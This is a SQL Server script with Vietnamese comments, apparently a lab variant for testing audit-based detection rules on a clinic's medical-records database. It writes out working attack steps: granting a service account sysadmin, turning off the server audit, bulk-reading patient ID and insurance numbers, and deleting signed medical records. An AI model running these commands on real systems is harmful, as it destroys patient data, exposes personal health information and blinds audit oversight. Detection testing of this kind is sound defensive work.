-- variant_disable_audit_first.sql  (BIEN THE SC3, chi dung o lan thu danh gia)
-- Kich ban 3 theo THU TU KHAC: tat audit TRUOC roi moi doc/xoa benh an.
-- Lab co lap. MITRE: T1562.001 (truoc), T1005/T1485 (sau).
--
-- Y NGHIA (truong hop tan cong doi thu tu/dien bien khac):
--   Ke tan cong co the tat audit NGAY DAU de "bit mat" truoc khi pha hoai. Bien the nay chung minh:
--   chinh lenh TAT AUDIT da sinh 33205 STATE=OFF -> SC3-V4 bat CRITICAL ngay, khong co whitelist cho ai.
--   Vay tat audit truoc KHONG tao diem mu: no kich hoat canh bao nghiem trong nhat. Sau khi audit OFF,
--   cac buoc DELETE/doc KHONG con sinh 33205 (dung nhu ke tan cong muon) - nhung da bi phat hien o buoc tat.
--   Day la ly do SC3-V4 chot chan nhom pha hoai (doi role, tat audit, DELETE/DROP/TRUNCATE) KHONG whitelist.
--
-- BAT BUOC: bien the chi chay o lan thu de DANH GIA, KHONG dung luc tune. Tien de: chay trong phien single-user
--   (local admin SVC_HIS_Database = sysadmin tam thoi; file tu them minh vao sysadmin vinh vien o buoc P2 duoi).
-- Thu tu: single-user mode -> file nay [P2 len sysadmin -> tat audit -> doc/xoa] (doc/xoa se KHONG con 33205).

-- CHAY FILE NAY TRONG PHIEN SINGLE-USER cua SVC_HIS_Database (local admin = sysadmin tam thoi), xem guide §7.3:
--   sau khi §7.4 reset da DROP sysadmin, SVC_HIS_Database khong con sysadmin -> ALTER SERVER ROLE/AUDIT se bi tu choi.
--   Phai leo thang lai qua single-user mode (net start MSSQLSERVER /m) roi moi chay file nay bang SVC_HIS_Database.
-- TACH MOC: role-change va tat-audit nam o 2 khoang rieng (VARIANT_P2 vs VARIANT_AUDITOFF) de muc 6b khang dinh
--   chinh lenh TAT AUDIT (khong phai lenh them role) sinh canh bao TP.

-- --- P2 (persistence): len sysadmin de du quyen tat audit + bypass DENY DELETE ---
SELECT SYSUTCDATETIME() AS VARIANT_P2_BatDau;
GO
ALTER SERVER ROLE [sysadmin] ADD MEMBER [CLINIC\SVC_HIS_Database];
GO
SELECT SYSUTCDATETIME() AS VARIANT_P2_KetThuc;
GO

-- Tach 2 khoang (them-role P2 vs tat-audit) cho moc KHONG the chong lan khi gan nhan.
--   Gan nhan dung --pad 5s (noi moi dau +-5s) -> 2 cua so cham nhau neu gap <= 2*pad = 10s.
--   Them do tre ghi 33205 (QUEUE_DELAY=1000ms). Chon gap 20s (> 2*pad + tre) de canh bao
--   tat-audit (SC3-VAR-AUDITOFF) KHONG the trum len moc ket thuc them-role (SC3-VAR-P2) -> moc 6b moi vung.
WAITFOR DELAY '00:00:20';
GO

-- --- B1: TAT AUDIT TRUOC (anti-forensics som). Chinh lenh nay sinh 33205 STATE=OFF -> SC3-V4 CRITICAL ---
SELECT SYSUTCDATETIME() AS VARIANT_AUDITOFF_BatDau;
GO
USE master;
GO
ALTER SERVER AUDIT [Audit_BaoVeDuLieuBenhAn_TT13] WITH (STATE = OFF);
GO
SELECT SYSUTCDATETIME() AS VARIANT_AUDITOFF_KetThuc;
GO

-- B2: doc hang loat + xoa benh an da ky. Luc nay audit da OFF nen KHONG sinh 33205 (dung y do tan cong).
--     Nhung hanh vi tat audit o B1 da bi bat. Day la bang chung chot chan khong whitelist cua V4.
SELECT MaBenhAn, SoCCCD, MaTheBHYT, HoTen FROM HIS_ClinicDB.dbo.HoSoBenhAn;
GO
DELETE FROM HIS_ClinicDB.dbo.HoSoBenhAn WHERE DaKySoTT13 = 1;
GO
